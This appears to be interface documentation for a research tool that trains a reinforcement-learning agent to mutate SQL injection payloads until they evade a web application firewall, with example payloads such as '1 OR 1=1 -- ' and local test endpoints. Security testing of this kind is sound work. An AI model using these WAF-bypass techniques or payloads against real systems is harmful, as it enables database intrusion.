# Interfaces

## 1. `baseline.py`

### `mutate_payload(...)`

```python
from baseline import mutate_payload

final_payload = mutate_payload(
    payload,
    waf=waf,
    ppo_checkpoint="models/ppo_s.pth",
    roberta_model_path="models/roberta-large",
    max_rounds=100,
    steps_per_round=10,
    top_k_actions=5,
    prompt_dialect="mysql",
    return_rounds=False,
)
```

Key arguments:

| Argument | Meaning |
| --- | --- |
| `waf` | object with `get_score(payload)` or `get_feedback(payload)` |
| `ppo_checkpoint` | PPO state dict (`models/ppo_s.pth` or `models/ppo_aggregate.pth`) |
| `roberta_model_path` | local `roberta-large` directory |
| `max_rounds` | outer WAF rounds |
| `steps_per_round` | mutation steps per round |
| `top_k_actions` | candidate actions per step |
| `enable_semantic_check` | run ReMIX's internal semantic comparator |
| `semantic_framework_path` | path to the semantic comparator, if enabled |
| `return_rounds` | return `(payload, rounds_used)` instead of only payload |

### `attack(...)`

```python
from baseline import attack

result = attack(payload, waf=waf, ppo_checkpoint=..., roberta_model_path=...)
```

Returns:

```json
{
  "original_payload": "...",
  "mutated_payload": "...",
  "waf_feedback": {"waf_passed": true, "effective_bypass": true, "...": "..."},
  "feedback_payload": "...",
  "rounds_used": 3,
  "changed": true
}
```

`waf_feedback` is the last real WAF/semantic verdict.  Reusing it avoids
querying the WAF twice for the same round.

## 2. `core.attack_core.WAFAttacker`

The underlying loop:

```python
from core.attack_core import WAFAttacker

runner = WAFAttacker(
    model_path="models/ppo_s.pth",
    roberta_local_path="models/roberta-large",
    device="cuda",
    max_steps=10,
    top_k_actions=5,
    prompt_dialect="mysql",
    enable_semantic_check=False,
)
candidate = runner.run_attack(payload, waf)
```

`run_attack()` returns the final candidate or `None` if no mutation passed the
gates.  `WAFAttacker` does not load a reward model; the real WAF (or the
semantic endpoint) is the judge at inference time.

For fast no-LLM validation, set `REMIX_STATIC_RULES=1`.  `WAFAttacker` then
uses `core/rule_script_mysql.py` (`--dialect mysql`) or
`core/rule_script_sqlite.py` (`--dialect sqlite`) as a drop-in
`StaticRuleWorker`; all 23 prompt/action IDs have fixed scripts and no action
is pre-disabled.

## 3. `core.target_waf.TargetWAF`

```python
from core.target_waf import TargetWAF

waf = TargetWAF(
    "http://127.0.0.1:9000/check",
    method="GET",
    payload_field="id",
    location="query_json",
    semantic=False,
    semantic_url="http://127.0.0.1:9100/execute",
    original_payload="1 OR 1=1 -- ",
)
score = waf.get_score(payload, original_id="sqli-002")
feedback = waf.get_feedback(payload, original_id="sqli-002")
```

`get_score()` returns `0.0` for allowed, `1.0` for blocked.  `get_feedback()`
returns the richer verdict with semantic fields.  Supported `location` values:
`query`, `query_json`, `form`, `json`, `raw`.

## 4. Training CLIs

### Reward model

```bash
python train/train_reward_model.py \
  --data-file data/adm_s_modsecurity_get.csv \
  --output-dir models/reward_model_modsec \
  --model-name bert-base-uncased \
  --epochs 5 --batch-size 16 --fp16
```

### PPO

```bash
python train/train_ppo_modsec.py \
  --reward-model models/reward_model_modsec \
  --output-dir runs/ppo_s_modsec_get \
  --seed-file data/adv_malicious.csv \
  --obs-model models/roberta-large \
  --init-weights runs/ppo_shared_init/init_policy.pth \
  --seed 42 --max-steps 10240 --workers 32
```

`--init-only` writes a shared initial policy without training.  `--resume`
loads a checkpoint and continues from `--start-step`.

Important defaults: 23 actions, state dimension 1047 (RoBERTa 1024 + action
one-hot 23), `lr=1e-5`, `gamma=0.99`, `eps_clip=0.2`, `k_epochs=20`,
`batch_size=1024`, `update_timestep=1024`.

## 5. Example CLI

`examples/run_attack.py` combines the interfaces:

```bash
python examples/run_attack.py \
  --payload "1 UNION SELECT NULL, @@VERSION -- " \
  --original-id sqli-001 \
  --waf-url http://127.0.0.1:9000/check \
  --method GET --location query_json --semantic \
  --ppo-checkpoint models/ppo_s.pth \
  --roberta-model models/roberta-large
```

Use `--enable-internal-semantic --semantic-framework <path>` only if you have
the optional semantic comparator; the default is external semantic checking
through `TargetWAF`.
